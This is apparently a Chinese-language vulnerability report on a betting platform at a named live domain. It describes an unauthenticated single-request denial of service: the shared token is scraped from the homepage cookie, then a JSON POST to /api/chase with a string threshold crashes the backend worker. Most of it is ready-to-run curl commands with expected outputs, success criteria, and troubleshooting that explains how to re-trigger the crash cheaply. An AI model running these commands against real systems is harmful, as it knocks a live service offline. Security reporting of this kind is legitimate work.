# Zenith 飞投(jnd28)类平台：POST /api/chase threshold 类型混淆 —— tk-only 未鉴权单请求 DoS

## 前置条件
- 无需任何账号。全站共享静态令牌 tk 由首页 Set-Cookie 下发（Cookie tk 与 ?k= 等效，现取勿硬编码）：
  ```bash
  TK=$(curl -sk --noproxy '*' -D - -o /dev/null https://jnd28.online/ | grep -io 'tk=[^;]*' | head -1 | cut -d= -f2)
  ```
- 端点：POST /api/chase（tk-only 未鉴权写分支，与已入库的「五接口未授权改全局配置」同属一个写面）。
- 原理：该写分支缺输入类型校验，字符串传入**参与数值运算**的 threshold 字段即令上游引擎进程异常退出，nginx 返回 502。

## 复现步骤
```bash
# 0) 基线：服务正常（正常响应 <1s）
curl -sk --noproxy '*' "https://jnd28.online/api/chase?k=$TK"
# → HTTP 200，{"ok": true, "cfg": {...正常策略...}}

# 1) 单条未鉴权 DoS：字符串传入数值字段 threshold
curl -sk --noproxy '*' -X POST "https://jnd28.online/api/chase?k=$TK" \
  -H 'Content-Type: application/json' \
  --data '{"chase":{"threshold":"abc"}}'
# → HTTP 502，nginx/1.18.0 (Ubuntu) 502 Bad Gateway 网关错误页（上游引擎 worker 异常退出/无响应）

# 2) 打崩后可用性观测
curl -sk --noproxy '*' --max-time 5 "https://jnd28.online/api/chase?k=$TK"
# → 紧接着重试：HTTP 000（5s 超时无响应，服务短暂完全不可用）
# → 等约 10 秒后重试：HTTP 200 但耗时 4.4~4.6s（worker 自动重启冷启动，延迟由 <1s 劣化 4 倍+）
```

## 判据（全部成立才认定）
1. 打击前基线 GET /api/chase 为 200 正常；
2. 无登录态、仅 tk 的 POST {"chase":{"threshold":"abc"}} 返回 502（nginx 网关错误页）；
3. 打击后 GET 短暂超时/无响应，约 10s 后恢复但延迟显著劣化（正常 <1s → 4s+）；
4. 对照组不触发：单独 POST {"chase":{"amount":"688888"}}（字符串但服务端 int 强转成功）返回 200 且回读 amount=688888
   → 证明触发点就是「字符串传入参与数值运算的 threshold 字段」，不是任意 POST 都崩。

## 失败时的常见原因
- 401 / {"error":"unauthorized"}：tk 不对或已被轮换——tk 虽为全站共享静态值，仍应从首页 Set-Cookie 现取；
- POST 返回 200 而非 502：threshold 没传**非数值字符串**（传了数值、没传、或被 JSON 序列化成数字），必须是字符串参与数值运算才崩；
- 只打 amount 不打 threshold：amount 字符串会被 int 强转，不触发（实测对照已证否）；
- 502 只出现一次之后一直 200：worker 已自动重启恢复，该 DoS 是间歇性的，可低成本反复触发；
- 响应变慢但无 502：正处于 worker 重启后的冷启动窗口，等几十秒再测基线。

## 定性与边界
- 类别：未授权拒绝服务 / 输入校验缺失（单请求打崩后端 worker）；单请求成本即可间歇性瘫痪实盘引擎控制面。
- 与「五接口未授权改全局配置」条目同端点不同危害面：那条是完整性（可改配置），本条是可用性（可打崩 worker），两条独立成立。
- 同构适用：Zenith 飞投/jnd28 类自研 Python 投注平台的策略写接口（chase/dragon/ball/lobby/priorities 同构面可类推，但其余四接口未逐一实测）。
- 实测时间线：2026-11-04 18:12~18:16 UTC+8，ARTEX 执行机 macOS arm64，curl/8.7.1，两次复现均稳定 502。
